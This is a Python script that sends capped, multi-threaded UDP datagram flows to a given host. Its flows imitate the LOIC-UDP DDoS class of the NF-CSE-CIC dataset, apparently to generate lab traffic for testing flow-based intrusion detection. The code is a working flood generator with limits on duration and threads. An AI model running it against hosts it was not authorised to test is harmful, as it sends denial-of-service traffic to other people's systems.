#!/usr/bin/env python3
"""Bounded UDP flows near the NF-CSE-CIC LOIC-UDP shape.

The training median for DDOS attack-LOIC-UDP is UDP to port 80, about 36
datagrams and 4215 bytes in one direction, with no reverse payload. Zeek
does not label raw UDP as HTTP, so L7 stays unknown (0).

Each socket uses one source port, so Zeek records one flow. The run stops
when --duration ends. Use only against the lab victim.
"""

from __future__ import annotations

import argparse
import socket
import threading
import time

PACKETS = 36
PAYLOAD = 117  # 36 * 117 = 4212 bytes, next to the training median 4215


def one_flow(host: str, port: int, packets: int, payload: int, pause: float) -> None:
    blob = b"U" * payload
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        for _ in range(packets):
            sock.sendto(blob, (host, port))
            if pause > 0:
                time.sleep(pause)
    except OSError:
        pass
    finally:
        sock.close()


def worker(host: str, port: int, stop: float, packets: int, payload: int, pause: float) -> None:
    while time.monotonic() < stop:
        one_flow(host, port, packets, payload, pause)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host")
    parser.add_argument("--port", type=int, default=80)
    parser.add_argument("--duration", type=float, default=45)
    parser.add_argument("--concurrency", type=int, default=20)
    parser.add_argument("--packets", type=int, default=PACKETS)
    parser.add_argument("--payload", type=int, default=PAYLOAD)
    parser.add_argument("--pause", type=float, default=0.01, help="Giay nghi giua hai goi cua cung mot flow")
    args = parser.parse_args()
    if args.port == 53:
        raise SystemExit("Khong gui UDP toi cong 53: hang doi canh bao bo cong nay.")
    duration = min(120.0, max(1.0, args.duration))
    workers = min(32, max(1, args.concurrency))
    packets = min(64, max(1, args.packets))
    payload = min(512, max(1, args.payload))

    stop = time.monotonic() + duration
    threads = [
        threading.Thread(
            target=worker,
            args=(args.host, args.port, stop, packets, payload, args.pause),
            daemon=True,
        )
        for _ in range(workers)
    ]
    print(
        f"UDP lab shape -> {args.host}:{args.port} "
        f"{duration:.0f}s c={workers} {packets} datagrams x {payload}B"
    )
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()


if __name__ == "__main__":
    main()
